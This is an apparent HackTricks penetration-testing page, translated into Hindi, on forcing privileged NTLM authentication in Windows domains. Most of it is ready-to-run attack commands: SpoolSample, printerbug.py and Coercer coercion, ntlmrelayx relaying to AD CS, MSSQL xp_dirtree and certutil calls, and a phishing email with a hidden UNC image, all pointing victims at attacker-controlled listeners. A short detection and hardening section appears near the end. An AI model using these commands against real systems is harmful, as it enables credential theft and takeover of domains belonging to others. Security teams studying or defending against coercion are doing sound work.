# <span class="translation-source-anchor" id="force-ntlm-privileged-authentication"></span>NTLM विशेषाधिकार-प्राप्त प्रमाणीकरण बाध्य करें

{{#include ../../banners/hacktricks-training.md}}

## SharpSystemTriggers

[**SharpSystemTriggers**](https://github.com/cube0x0/SharpSystemTriggers) C# में MIDL कंपाइलर का उपयोग करके कोड किए गए **रिमोट प्रमाणीकरण ट्रिगर्स** का एक **संग्रह** है, ताकि तृतीय-पक्ष निर्भरताओं से बचा जा सके।

## <span class="translation-source-anchor" id="spooler-service-abuse"></span>स्पूलर सेवा का दुरुपयोग

यदि _**प्रिंट स्पूलर**_ सेवा **सक्षम है,** तो आप पहले से ज्ञात AD क्रेडेंशियल का उपयोग करके डोमेन कंट्रोलर के प्रिंट सर्वर से नए प्रिंट जॉब पर **अपडेट** **माँग** सकते हैं और बस उसे **किसी सिस्टम को सूचना भेजने** के लिए कह सकते हैं।\
ध्यान दें कि जब प्रिंटर किसी मनमाने सिस्टम को सूचना भेजता है, तो उसे उस **सिस्टम** के सामने **प्रमाणीकरण करना** पड़ता है। इसलिए, हमलावर _**प्रिंट स्पूलर**_ सेवा को किसी मनमाने सिस्टम के सामने प्रमाणीकरण करने के लिए बाध्य कर सकता है, और इस प्रमाणीकरण में सेवा **कंप्यूटर खाते का उपयोग** करेगी।

अंदरूनी तौर पर, क्लासिक **PrinterBug** प्रिमिटिव **`RpcRemoteFindFirstPrinterChangeNotificationEx`** का **`\\PIPE\\spoolss`** पर दुरुपयोग करता है। हमलावर पहले प्रिंटर/सर्वर हैंडल खोलता है और फिर `pszLocalMachine` में एक नकली क्लाइंट नाम देता है, जिससे लक्षित स्पूलर **हमलावर-नियंत्रित होस्ट को वापस** एक सूचना चैनल बनाता है। इसीलिए इसका प्रभाव प्रत्यक्ष कोड निष्पादन के बजाय **आउटबाउंड प्रमाणीकरण को बाध्य करना** है।<sup>[[2]](#references)</sup>\
यदि आप स्पूलर में ही **RCE/LPE** खोज रहे हैं, तो [PrintNightmare](printnightmare.md) देखें। यह पृष्ठ **कोअर्शन और रिले** पर केंद्रित है।

### <span class="translation-source-anchor" id="finding-windows-servers-on-the-domain"></span>डोमेन पर Windows सर्वर ढूँढना

Windows होस्ट की सूची बनाने के लिए PowerShell का उपयोग करें। सर्वर आमतौर पर सबसे प्राथमिकता वाले लक्ष्य होते हैं, इसलिए पहले उन पर ध्यान दें:

```bash
Get-ADComputer -Filter {(OperatingSystem -like "*Windows Server*") -and (Enabled -eq $true)} -Properties DNSHostName |
  Select-Object -ExpandProperty DNSHostName > servers.txt
```

### <span class="translation-source-anchor" id="finding-spooler-services-listening"></span>सुनने वाली स्पूलर सेवाएँ ढूँढना

@mysmartlogin (Vincent Le Toux) के [SpoolerScanner](https://github.com/NotMedic/NetNTLMtoSilverTicket) के थोड़े संशोधित संस्करण का उपयोग करके देखें कि Spooler Service सुन रही है या नहीं:

```bash
. .\Get-SpoolStatus.ps1
ForEach ($server in Get-Content servers.txt) {Get-SpoolStatus $server}
```

आप Linux पर `rpcdump.py` का उपयोग भी कर सकते हैं और **MS-RPRN** प्रोटोकॉल खोज सकते हैं:

```bash
rpcdump.py DOMAIN/USER:PASSWORD@SERVER.DOMAIN.COM | grep MS-RPRN
```

या Linux से **NetExec/CrackMapExec** के साथ होस्ट का तुरंत परीक्षण करें:

```bash
nxc smb targets.txt -u user -p password -M spooler
```

यदि आप केवल यह जाँचने के बजाय कि स्पूलर एंडपॉइंट मौजूद है या नहीं, **कोअर्शन सतहों की गणना** करना चाहते हैं, तो **Coercer स्कैन मोड** का उपयोग करें:<sup>[[5]](#references)</sup>

```bash
coercer scan -u user -p password -d domain -t TARGET --filter-protocol-name MS-RPRN
coercer scan -u user -p password -d domain -t TARGET --filter-pipe-name spoolss
```

यह उपयोगी है, क्योंकि EPM में एंडपॉइंट दिखने से केवल इतना पता चलता है कि प्रिंट RPC इंटरफ़ेस पंजीकृत है। इससे यह **गारंटी नहीं** मिलती कि आपकी मौजूदा अनुमतियों के साथ हर कोअर्शन विधि तक पहुँचा जा सकता है या होस्ट उपयोगी प्रमाणीकरण प्रवाह उत्पन्न करेगा।

### <span class="translation-source-anchor" id="ask-the-service-to-authenticate-against-an-arbitrary-host"></span>सेवा से किसी मनमाने होस्ट के सामने प्रमाणीकरण करने को कहें

आप [मूल रिपॉज़िटरी से SpoolSample](https://github.com/leechristensen/SpoolSample) कंपाइल कर सकते हैं।

```bash
SpoolSample.exe <TARGET> <RESPONDERIP>
```

या यदि आप Linux पर हैं, तो [**3xocyte का dementor.py**](https://github.com/NotMedic/NetNTLMtoSilverTicket) या [**printerbug.py**](https://github.com/dirkjanm/krbrelayx/blob/master/printerbug.py) का उपयोग करें

```bash
python dementor.py -d domain -u username -p password <RESPONDERIP> <TARGET>
printerbug.py 'domain/username:password'@<Printer IP> <RESPONDERIP>
```

**Coercer** के साथ, आप स्पूलर इंटरफ़ेस को सीधे लक्षित कर सकते हैं और यह अनुमान लगाने से बच सकते हैं कि कौन-सा RPC मेथड उपलब्ध है:<sup>[[5]](#references)</sup>

```bash
coercer coerce -u user -p password -d domain -t TARGET -l LISTENER --filter-protocol-name MS-RPRN
coercer coerce -u user -p password -d domain -t TARGET -l LISTENER --filter-method-name RpcRemoteFindFirstPrinterChangeNotificationEx
```

### <span class="translation-source-anchor" id="modern-rpc-over-tcp-callbacks"></span>आधुनिक RPC-over-TCP कॉलबैक

यह न मानें कि सफल `RpcRemoteFindFirstPrinterChangeNotificationEx` कॉल से TCP/445 पर ट्रैफ़िक आना ही चाहिए। **Windows 11 22H2 और इसके बाद के संस्करण, प्रिंट संचार के लिए डिफ़ॉल्ट रूप से TCP पर RPC का उपयोग करते हैं**; नीति या `RpcUseNamedPipeProtocol=1` द्वारा फिर से सक्षम किए जाने तक, नामित पाइप पर RPC अक्षम रहता है। इसलिए, केवल पुराने SMB पर काम करने वाले लिसनर यह रिपोर्ट कर सकते हैं कि ट्रिगर भेजा गया, जबकि उन्हें कॉलबैक कभी मिलता ही नहीं। Microsoft सामान्य प्रिंट RPC के लिए TCP/135 (Endpoint Mapper) और डायनेमिक RPC पोर्टों का दस्तावेज़ देता है। संगठन इस रेंज को सीमित कर सकते हैं या प्रिंट RPC के लिए एक निश्चित पोर्ट चुन सकते हैं।<sup>[[10]](#references)</sup>

मौजूदा **Impacket `ntlmrelayx.py`** में RPC रिले सर्वर और एक छोटा Endpoint Mapper शामिल है, जो डिफ़ॉल्ट रूप से TCP/135 पर सक्षम होता है। यह समर्थन जून 2025 में खास तौर पर प्रदर्शित PrinterBug-to-AD-CS श्रृंखला के साथ मर्ज किया गया था, जिससे प्रमाणीकृत RPC कॉलबैक को तब भी रिले किया जा सकता है, जब पीड़ित SMB/WebDAV पर वापस न जाए।<sup>[[11]](#references)</sup>

RPC रिले/EPM समर्थन **Impacket 0.13.0 और इसके बाद के संस्करणों** में शामिल है। TCP/135 लिसनर न मिलने की जाँच करने से पहले, पुष्टि करें कि पुराना पैकेज्ड `ntlmrelayx.py` तो नहीं चलाया जा रहा; हेल्प आउटपुट में RPC सर्वर के दोनों स्विच दिखाई देने चाहिए।<sup>[[12]](#references)</sup>

```bash
python3 -m pip show impacket | grep '^Version:'
ntlmrelayx.py -h | grep -E -- '--rpc-port|--no-rpc-server'
```

```bash
# Recent Impacket: the RPC/EPM listener starts automatically on TCP/135
# Use --template DomainController instead when coercing a DC
sudo ntlmrelayx.py -t 'http://ca.corp.local/certsrv/certfnsh.asp' \
  --adcs --template Machine -smb2support

# Trigger after the listener is ready; use a name/address reachable by the victim
printerbug.py 'corp.local/user:password'@TARGET ATTACKER_FQDN
```

रिले आउटपुट में `Setting up RPC Server on port 135` और `RPCD: Received connection` खोजें। अगर RPC कॉल अपेक्षित त्रुटि लौटाता है, लेकिन लिसनर तक कुछ नहीं पहुँचता, तो पीड़ित की प्रिंट RPC ट्रांसपोर्ट नीति, आउटबाउंड फ़िल्टरिंग, DNS रिज़ॉल्यूशन और यह जाँचें कि TCP/135 पहले से किसी अन्य प्रक्रिया के स्वामित्व में तो नहीं है। यह भी सुनिश्चित करें कि `ntlmrelayx` को `--no-rpc-server` के साथ शुरू नहीं किया गया था।

### <span class="translation-source-anchor" id="forcing-http-instead-of-smb-with-webclient"></span>WebClient के साथ SMB के बजाय HTTP को बाध्य करना

जिन सिस्टमों में अब भी **नामित पाइप पर RPC** का उपयोग होता है (पुराने बिल्ड या नीति से बहाल किया गया व्यवहार), उनमें क्लासिक PrinterBug आम तौर पर `\\attacker\share` पर **SMB** प्रमाणीकरण करवाता है, जो अब भी **कैप्चर** के लिए उपयोगी है, **HTTP लक्ष्यों पर रिले** करने या **जहाँ SMB साइनिंग मौजूद न हो, वहाँ रिले** करने के लिए।\
हालाँकि, **SMB से SMB** रिले करना अक्सर **SMB साइनिंग** के कारण अवरुद्ध हो जाता है, इसलिए ऑपरेटर इसके बजाय **HTTP/WebDAV** प्रमाणीकरण को बाध्य करना पसंद कर सकते हैं। यह ऊपर बताए गए RPC-over-TCP व्यवहार का विकल्प नहीं है।

यदि लक्ष्य पर **WebClient** सेवा चल रही है, तो लिसनर को ऐसे रूप में निर्दिष्ट किया जा सकता है जिससे Windows **HTTP पर WebDAV** का उपयोग करे:

```bash
printerbug.py 'domain/username:password'@TARGET 'ATTACKER@80/share'
coercer coerce -u user -p password -d domain -t TARGET -l ATTACKER --http-port 80 --filter-protocol-name MS-RPRN
```

यह **`ntlmrelayx --adcs`** या अन्य HTTP रिले लक्ष्यों के साथ चेन बनाने में खास तौर पर उपयोगी है, क्योंकि इससे बाध्य किए गए कनेक्शन पर SMB रिले की संभावना पर निर्भर नहीं रहना पड़ता। ध्यान देने वाली अहम बात यह है कि HTTP/WebDAV वेरिएंट के काम करने के लिए पीड़ित पर **WebClient चलना चाहिए**।

### <span class="translation-source-anchor" id="combining-with-unconstrained-delegation"></span>अप्रतिबंधित प्रत्यायोजन के साथ संयोजन

यदि किसी हमलावर ने [अप्रतिबंधित प्रत्यायोजन](unconstrained-delegation.md) के लिए कॉन्फ़िगर किए गए कंप्यूटर से समझौता कर लिया है, तो वह **प्रिंटर से उस कंप्यूटर पर प्रमाणीकरण करवा सकता है**। इसके बाद प्रिंटर कंप्यूटर खाते का **TGT** , अप्रतिबंधित-प्रत्यायोजन होस्ट की मेमोरी में कैश हो जाता है, जहाँ हमलावर उसे प्राप्त करके [टिकट पास करें](pass-the-ticket.md) के ज़रिए दोबारा इस्तेमाल कर सकता है।

### <span class="translation-source-anchor" id="detection-and-hardening-notes"></span>पहचान और सुरक्षा-सुदृढ़ीकरण संबंधी सुझाव

ऐसे DC, PAW या सर्वर से PrinterBug हटाने का सबसे विश्वसनीय तरीका, जहाँ प्रिंटिंग नहीं होती, Spooler को रोकना और अक्षम करना है। जहाँ प्रिंटिंग आवश्यक हो, वहाँ TCP/445 को कॉलबैक पथ पर अवरुद्ध करना पर्याप्त है—यह मानने के बजाय, हर संभावित रिले गंतव्य को सुरक्षित बनाएँ (SMB सर्वर साइनिंग, LDAP साइनिंग/चैनल बाइंडिंग और AD CS जैसी HTTP सेवाओं पर EPA)।<sup>[[1]](#references)</sup>

```powershell
Stop-Service Spooler -Force
Set-Service Spooler -StartupType Disabled
```

यदि होस्ट को अभी भी **स्थानीय प्रिंटिंग** की आवश्यकता है, तो अधिक सीमित नियंत्रण GPO `Computer Configuration → Administrative Templates → Printers → Allow Print Spooler to accept client connections = Disabled` है। यह सेवा को स्थानीय रूप से उपलब्ध रखते हुए स्पूलर को दूरस्थ क्लाइंट कनेक्शन (और प्रिंटर साझाकरण) स्वीकार करने से रोकता है; इसे लागू करने के बाद स्पूलर पुनः आरंभ करें, फिर ऊपर दिए गए MS-RPRN पहुँच-जाँच दोहराएँ।<sup>[[13]](#references)</sup>

डिटेक्शन में MS-RPRN UUID `12345678-1234-abcd-ef00-0123456789ab` पर प्रमाणित कॉल का सहसंबंध होना चाहिए—विशेष रूप से opnum 62/65 के साथ गैर-स्थानीय कॉलबैक मान—और स्पूलर होस्ट से तुरंत होने वाला आउटबाउंड SMB, HTTP या RPC कनेक्शन। सिर्फ़ `\PIPE\spoolss` तक पहुँच को नहीं, बल्कि **इंटरफ़ेस UUID/opnum और स्रोत/गंतव्य युग्मों** को आधाररेखा में शामिल करें, क्योंकि मौजूदा प्रिंट स्टैक कॉलबैक को RPC-over-TCP पर भेज सकते हैं।<sup>[[1]](#references)[[10]](#references)[[11]](#references)</sup>

## <span class="translation-source-anchor" id="rpc-force-authentication"></span>RPC फ़ोर्स ऑथेंटिकेशन

[Coercer](https://github.com/p0dalirius/Coercer)<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="rpc-unc-path-coercion-matrix-interfacesopnums-that-trigger-outbound-auth"></span>RPC UNC-पथ कोर्सन मैट्रिक्स (वे इंटरफ़ेस/opnum जो आउटबाउंड ऑथेंटिकेशन शुरू करते हैं)
- MS-RPRN (प्रिंट सिस्टम रिमोट प्रोटोकॉल)
  - पाइप: \\PIPE\\spoolss
  - यदि UUID: 12345678-1234-abcd-ef00-0123456789ab
  - Opnum: 62 RpcRemoteFindFirstPrinterChangeNotification; 65 RpcRemoteFindFirstPrinterChangeNotificationEx
  - टूल: PrinterBug / SpoolSample / Coercer<sup>[[1]](#references)[[6]](#references)</sup>
- MS-PAR (प्रिंट सिस्टम एसिंक्रोनस रिमोट)
  - पाइप: \\PIPE\\spoolss
  - यदि UUID: 76f03f96-cdfd-44fc-a22c-64950a001209
  - नोट: उसी स्पूलर पाइप पर एसिंक्रोनस प्रिंट इंटरफ़ेस; किसी दिए गए होस्ट पर उपलब्ध तरीकों की गणना करने के लिए Coercer का उपयोग करें<sup>[[1]](#references)[[6]](#references)</sup>
- MS-EFSR (एन्क्रिप्टिंग फ़ाइल सिस्टम रिमोट प्रोटोकॉल)
  - पाइप: \\PIPE\\efsrpc (इसके अलावा \\PIPE\\lsarpc, \\PIPE\\samr, \\PIPE\\lsass, \\PIPE\\netlogon के ज़रिए भी)
  - IF UUID: c681d488-d850-11d0-8c52-00c04fd90f7e ; df1941c5-fe89-4e79-bf10-463657acf44d
  - आमतौर पर दुरुपयोग किए जाने वाले Opnum: 0, 4, 5, 6, 7, 12, 13, 15, 16
  - टूल: PetitPotam<sup>[[1]](#references)[[6]](#references)[[7]](#references)</sup>
- MS-DFSNM (DFS नेमस्पेस प्रबंधन)
  - पाइप: \\PIPE\\netdfs
  - यदि UUID: 4fc742e0-4a10-11cf-8273-00aa004ae673
  - ऑप्नम: 12 NetrDfsAddStdRoot; 13 NetrDfsRemoveStdRoot
  - टूल: DFSCoerce<sup>[[1]](#references)[[6]](#references)[[8]](#references)</sup>
- MS-FSRVP (फ़ाइल सर्वर रिमोट VSS)
  - पाइप: \\PIPE\\FssagentRpc
  - यदि UUID: a8e0653c-2744-4389-a61d-7373df8b2292
  - ऑप्नम: 8 IsPathSupported; 9 IsPathShadowCopied
  - टूल: ShadowCoerce<sup>[[1]](#references)[[6]](#references)[[9]](#references)</sup>
- MS-EVEN (इवेंट लॉग रिमोटिंग)
  - पाइप: \\PIPE\\even
  - यदि UUID: 82273fdc-e32a-18c3-3f78-827929dc23ea
  - ऑप्नम: 9 ElfrOpenBELW
  - टूल: CheeseOunce<sup>[[1]](#references)</sup>

नोट: ये विधियाँ ऐसे पैरामीटर स्वीकार करती हैं जिनमें UNC पथ हो सकता है (उदा., `\\attacker\share`)। प्रोसेस किए जाने पर, Windows उस UNC से प्रमाणित होगा (मशीन/उपयोगकर्ता संदर्भ), जिससे NetNTLM कैप्चर या रिले करना संभव होगा।\
स्पूलर के दुरुपयोग के लिए, **MS-RPRN ऑप्नम 65** अब भी सबसे आम और सबसे अच्छी तरह दस्तावेज़ीकृत प्रिमिटिव है, क्योंकि प्रोटोकॉल विनिर्देश स्पष्ट रूप से कहता है कि सर्वर, `pszLocalMachine` द्वारा निर्दिष्ट क्लाइंट के लिए एक नोटिफ़िकेशन चैनल बनाता है।<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="ms-even-elfropenbelw-opnum-9-coercion"></span>MS-EVEN: ElfrOpenBELW (ऑप्नम 9) कोएर्शन
- इंटरफ़ेस: \\PIPE\\even पर MS-EVEN (IF UUID 82273fdc-e32a-18c3-3f78-827929dc23ea)<sup>[[3]](#references)</sup>
- कॉल सिग्नेचर: ElfrOpenBELW(UNCServerName, BackupFileName="\\\\attacker\\share\\backup.evt", MajorVersion=1, MinorVersion=1, LogHandle)<sup>[[4]](#references)</sup>
- प्रभाव: लक्ष्य दिए गए बैकअप लॉग पथ को खोलने का प्रयास करता है और हमलावर-नियंत्रित UNC से प्रमाणित होता है।<sup>[[1]](#references)</sup>
- व्यावहारिक उपयोग: Tier 0 परिसंपत्तियों (DC/RODC/Citrix आदि) से NetNTLM उत्सर्जित करवाएँ, फिर उसे AD CS एंडपॉइंट (ESC8/ESC11 परिदृश्य) या अन्य विशेषाधिकार प्राप्त सेवाओं तक रिले करें।<sup>[[1]](#references)</sup>

## PrivExchange

`PrivExchange` हमला **Exchange Server के `PushSubscription` फ़ीचर** में पाई गई एक खामी का परिणाम है। यह फ़ीचर किसी भी डोमेन उपयोगकर्ता, जिसके पास मेलबॉक्स हो, को Exchange सर्वर से HTTP पर क्लाइंट द्वारा दिए गए किसी भी होस्ट से प्रमाणित होने के लिए बाध्य करने देता है।

डिफ़ॉल्ट रूप से, **Exchange सेवा SYSTEM के रूप में चलती है** और उसे अत्यधिक विशेषाधिकार दिए जाते हैं (विशेष रूप से, 2019 के संचयी अपडेट से पहले डोमेन पर इसके पास **WriteDacl विशेषाधिकार** होते हैं)। इस खामी का शोषण करके **जानकारी को LDAP तक रिले करना और फिर डोमेन NTDS डेटाबेस निकालना** संभव है। ऐसे मामलों में जहाँ LDAP को रिले करना संभव नहीं है, इस खामी का उपयोग करके डोमेन के भीतर अन्य होस्ट तक रिले और प्रमाणीकरण किया जा सकता है। इस हमले का सफल दोहन किसी भी प्रमाणित डोमेन उपयोगकर्ता खाते से तुरंत डोमेन एडमिन तक पहुँच प्रदान करता है।

## <span class="translation-source-anchor" id="inside-windows"></span>Windows के भीतर

यदि आप पहले से ही Windows मशीन के भीतर हैं, तो आप Windows को विशेषाधिकार प्राप्त खातों का उपयोग करके किसी सर्वर से कनेक्ट करने के लिए बाध्य कर सकते हैं:

### Defender MpCmdRun

```bash
C:\ProgramData\Microsoft\Windows Defender\platform\4.18.2010.7-0\MpCmdRun.exe -Scan -ScanType 3 -File \\<YOUR IP>\file.txt
```

### MSSQL

```sql
EXEC xp_dirtree '\\10.10.17.231\pwn', 1, 1
```

[MSSQLPwner](https://github.com/ScorpionesLabs/MSSqlPwner)

```shell
# Issuing NTLM relay attack on the SRV01 server
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on chain ID 2e9a3696-d8c2-4edd-9bcc-2908414eeb25
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -chain-id 2e9a3696-d8c2-4edd-9bcc-2908414eeb25 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on the local server with custom command
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth ntlm-relay 192.168.45.250
```

या इस अन्य तकनीक का उपयोग करें: [https://github.com/p0dalirius/MSSQL-Analysis-Coerce](https://github.com/p0dalirius/MSSQL-Analysis-Coerce)

### Certutil

NTLM प्रमाणीकरण को बाध्य करने के लिए certutil.exe lolbin (Microsoft द्वारा हस्ताक्षरित बाइनरी) का उपयोग करना संभव है:

```bash
certutil.exe -syncwithWU  \\127.0.0.1\share
```

## <span class="translation-source-anchor" id="html-injection"></span>HTML इंजेक्शन

### <span class="translation-source-anchor" id="via-email"></span>ईमेल के ज़रिए

यदि आपको उस उपयोगकर्ता का **ईमेल पता** मालूम है जो उस मशीन में लॉग इन करता है, जिस पर आप हमला करना चाहते हैं, तो आप उसे बस **1x1 छवि वाला ईमेल** भेज सकते हैं, जैसे कि

```html
<img src="\\10.10.17.231\test.ico" height="1" width="1" />
```

जब पीड़ित इसे खोलता है, तो Windows प्रमाणीकरण करने का प्रयास करता है।

### MitM

यदि आप MitM हमला कर सकते हैं और पीड़ित द्वारा देखे जा रहे पृष्ठ में HTML इंजेक्ट कर सकते हैं, तो ऐसी छवि इंजेक्ट करने का प्रयास करें:

```html
<img src="\\10.10.17.231\test.ico" height="1" width="1" />
```

## <span class="translation-source-anchor" id="other-ways-to-force-and-phish-ntlm-authentication"></span>NTLM प्रमाणीकरण को बाध्य करने और फ़िश करने के अन्य तरीके


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

## <span class="translation-source-anchor" id="cracking-ntlmv1"></span>NTLMv1 क्रैक करना

यदि आप [NTLMv1 चैलेंज कैप्चर कर सकते हैं, तो उन्हें क्रैक करने का तरीका यहाँ पढ़ें](../ntlm/index.html#ntlmv1-attack)।\
_याद रखें कि NTLMv1 को क्रैक करने के लिए आपको Responder चैलेंज को "1122334455667788" पर सेट करना होगा_



## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Unit 42 – प्रमाणीकरण को बाध्य करने की तकनीक लगातार विकसित हो रही है](https://unit42.paloaltonetworks.com/authentication-coercion/)
- [2] [Microsoft – MS-RPRN: RpcRemoteFindFirstPrinterChangeNotificationEx (ऑपरेशन संख्या 65)](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-rprn/eb66b221-1c1f-4249-b8bc-c5befec2314d)
- [3] [Microsoft – MS-EVEN: EventLog रिमोटिंग प्रोटोकॉल](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-even/55b13664-f739-4e4e-bd8d-04eeda59d09f)
- [4] [Microsoft – MS-EVEN: ElfrOpenBELW (ऑपरेशन संख्या 9)](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-even/4db1601c-7bc2-4d5c-8375-c58a6f8fc7e1)
- [5] [p0dalirius – Coercer](https://github.com/p0dalirius/Coercer)
- [6] [p0dalirius – विंडोज़-कोअर्स्ड-ऑथेंटिकेशन-मेथड्स](https://github.com/p0dalirius/windows-coerced-authentication-methods)
- [7] [PetitPotam (MS-EFSR)](https://github.com/topotam/PetitPotam)
- [8] [DFSCoerce (MS-DFSNM)](https://github.com/Wh04m1001/DFSCoerce)
- [9] [ShadowCoerce (MS-FSRVP)](https://github.com/ShutdownRepo/ShadowCoerce)
- [10] [माइक्रोसॉफ्ट – Windows 11 में प्रिंट के लिए RPC कनेक्शन अपडेट](https://learn.microsoft.com/en-us/troubleshoot/windows-client/printing/windows-11-rpc-connection-updates-for-print)
- [11] [Fortra Impacket – ntlmrelayx के लिए RPC रिले सर्वर और एंडपॉइंट मैपर](https://github.com/fortra/impacket/pull/1974)
- [12] [Fortra Impacket 0.13.0 रिलीज़](https://github.com/fortra/impacket/releases/tag/impacket_0_13_0)
- [13] [माइक्रोसॉफ्ट – नीति CSP: प्रिंट स्पूलर को क्लाइंट कनेक्शन स्वीकार करने की अनुमति दें](https://learn.microsoft.com/en-us/windows/client-management/mdm/policy-csp-admx-printing2)
{{#include ../../banners/hacktricks-training.md}}
